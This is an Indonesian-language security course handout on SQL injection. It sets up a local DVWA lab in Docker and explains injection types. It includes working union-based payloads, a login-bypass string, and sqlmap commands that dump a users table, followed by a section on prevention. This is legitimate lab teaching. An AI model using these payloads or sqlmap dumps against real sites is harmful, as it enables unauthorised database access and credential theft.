# 💉 Pertemuan 9: Web Application Security - SQL Injection

## Daftar Isi
0. [Setup Lab (Wajib Dibaca Dulu)](#0-setup-lab-wajib-dibaca-dulu)
1. [Pengantar SQL Injection](#1-pengantar-sql-injection)
2. [Cara Kerja SQL Injection](#2-cara-kerja-sql-injection)
3. [Jenis-Jenis SQL Injection](#3-jenis-jenis-sql-injection)
4. [Hands-On: Setup Lab DVWA (Damn Vulnerable Web App)](#4-hands-on-setup-lab-dvwa-damn-vulnerable-web-app)
5. [Hands-On: Manual Union-Based SQL Injection](#5-hands-on-manual-union-based-sql-injection)
6. [Hands-On: Automated SQL Injection dengan sqlmap](#6-hands-on-automated-sql-injection-dengan-sqlmap)
7. [Deteksi dan Pencegahan](#7-deteksi-dan-pencegahan)
8. [Latihan Mandiri](#8-latihan-mandiri)

---

## 0. Setup Lab (Wajib Dibaca Dulu)

Lab Pertemuan 9, 10, dan 11 memakai **satu compose file yang sama**: `Labs/docker-compose-p9.yml` (2 container: `attacker-web` dan `dvwa-target`). Clone dulu repository-nya kalau belum:

```bash
git clone https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank.git
cd Network-Security-Course-Bank/Labs

docker compose -f docker-compose-p9.yml up -d
docker compose -f docker-compose-p9.yml ps
```

Output `ps` harus menunjukkan 2 container `Up`: `attacker-web` dan `dvwa-target`.

### ⚠️ Langkah WAJIB sebelum login DVWA

Database DVWA masih kosong saat container baru dibuat. Kalau langkah ini dilewati, login akan selalu gagal:

1. Buka browser → `http://localhost:8080/setup.php`
2. Scroll ke bawah, klik tombol **Create / Reset Database**
3. Tunggu sampai muncul pesan sukses (tabel-tabel dibuat)
4. Buka `http://localhost:8080/login.php` → login dengan `admin` / `password`
5. Klik menu **DVWA Security** (sidebar kiri) → set level ke **Low** → klik **Submit**

### Install tools di attacker-web (sekali saja)

```bash
docker compose -f docker-compose-p9.yml exec attacker-web bash
apt-get update && apt-get install -y sqlmap curl nmap nikto python3 python3-pip
```

> Image Kali diunduh langsung dari internet saat `apt-get`, jadi proses ini butuh koneksi internet dan memakan waktu ±2-3 menit sekali di awal. Setelah itu tools tetap ada selama container belum dihapus (`down -v`).

### Cleanup setelah selesai praktik

```bash
cd Labs
docker compose -f docker-compose-p9.yml down -v
```

---

## 1. Pengantar SQL Injection

**SQL Injection (SQLi)** adalah kerentanan keamanan web yang memungkinkan penyerang untuk mengganggu query yang dibuat oleh aplikasi ke database. Penyerang biasanya dapat melihat data yang tidak seharusnya mereka akses, atau bahkan mengubah/menghapus data tersebut.

---

## 2. Cara Kerja SQL Injection

SQLi terjadi ketika aplikasi mengambil input pengguna dan menggabungkannya langsung ke dalam query SQL tanpa sanitasi yang benar.

```sql
-- Query Normal di Server
"SELECT * FROM users WHERE id = " + userInput;

-- Jika userInput = 1
SELECT * FROM users WHERE id = 1;

-- Jika userInput = 1 OR 1=1
SELECT * FROM users WHERE id = 1 OR 1=1; -- Menampilkan SEMUA user!
```

---

## 3. Jenis-Jenis SQL Injection

1. **In-band SQLi (Classic)**: Penyerang menggunakan saluran komunikasi yang sama untuk melancarkan serangan dan mengambil hasil (misal: Union-based atau Error-based).
2. **Inferential SQLi (Blind)**: Penyerang tidak bisa melihat data langsung, tapi bisa menyimpulkan data berdasarkan respon server (misal: Boolean-based atau Time-based).
3. **Out-of-band SQLi**: Penyerang menggunakan saluran komunikasi berbeda (misal: DNS atau HTTP request dari database).

---

## 4. Hands-On: Setup Lab DVWA (Damn Vulnerable Web App)

Container DVWA (`dvwa-target`) sudah dijalankan di [section 0](#0-setup-lab-wajib-dibaca-dulu) di atas.

1. Pastikan `docker compose -f docker-compose-p9.yml ps` menunjukkan `dvwa-target` berstatus `Up`.
2. Akses `http://localhost:8080`.
3. Login dengan `admin` / `password` (kalau gagal, ulangi langkah "Create / Reset Database" di section 0).
4. Klik **DVWA Security** dan set level ke **Low**.
5. Pilih menu **SQL Injection**.

---

## 5. Hands-On: Manual Union-Based SQL Injection

### Langkah 1: Mencari Titik Kerentanan
Masukkan `'` (petik tunggal) di kolom User ID. Jika muncul error SQL, berarti aplikasi rentan.

### Langkah 2: Menentukan Jumlah Kolom
Gunakan `ORDER BY`:
```sql
1' ORDER BY 1#  -- OK
1' ORDER BY 2#  -- OK
1' ORDER BY 3#  -- ERROR (Berarti ada 2 kolom)
```

### Langkah 3: Menampilkan Data via UNION
Cari tahu kolom mana yang ditampilkan di layar:
```sql
1' UNION SELECT 1,2#
```

### Langkah 4: Mengambil Informasi Database
```sql
1' UNION SELECT database(), user()#
```

---

## 6. Hands-On: Automated SQL Injection dengan sqlmap

`sqlmap` adalah tool open-source yang mendeteksi dan mengeksploitasi celah SQLi secara otomatis.

### 6.1 Cara Mengambil Cookie PHPSESSID

Di browser (sudah login DVWA, security level Low):
1. Tekan `F12` → tab **Application/Storage** → **Cookies** → `localhost`
2. Copy value dari `PHPSESSID` dan `security` (harus `low`)

### 6.2 Scan Dasar

Masuk ke container attacker (`docker compose -f ../Labs/docker-compose-p9.yml exec attacker-web bash`), lalu:

```bash
# Ganti PHPSESSID_ANDA dengan hasil langkah 6.1. attacker-web -> dvwa-target
# sudah bisa saling terhubung lewat network Docker (web-lab).
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch
```

### 6.3 Mengambil Nama Database
```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --dbs
```

### 6.4 Dump Tabel Users
```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" -D dvwa -T users --dump
```

> **Troubleshooting:** Kalau sqlmap balas "target URL content is stable" atau 0 parameter rentan, pastikan `security=low` ikut dikirim di cookie — DVWA level Medium/High sengaja menyulitkan sqlmap.

---

## 7. Deteksi dan Pencegahan

### 7.1 Prepared Statements (Parameterized Queries)
Ini adalah cara paling efektif. Data pengguna tidak lagi dianggap sebagai bagian dari perintah SQL.

```php
// Contoh PHP PDO - AMAN
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
```

### 7.2 Input Validation & Sanitization
Hanya terima input yang sesuai format (misal: ID harus angka).

### 7.3 Principle of Least Privilege
Database user untuk aplikasi web sebaiknya tidak memiliki akses `root` atau `DROP TABLE`.

---

## 8. Latihan Mandiri

### Latihan 1: Blind SQL Injection
Coba menu **SQL Injection (Blind)** di DVWA. Gunakan `sqlmap` dengan flag `--technique=B` untuk melihat bagaimana tool tersebut bekerja tanpa output data langsung.

### Latihan 2: Bypass Login
Cari aplikasi web latihan lain dan coba bypass form login menggunakan `' OR '1'='1`.

---

## 📚 Repository
GitHub: https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank

Lab compose: `Labs/docker-compose-p9.yml`
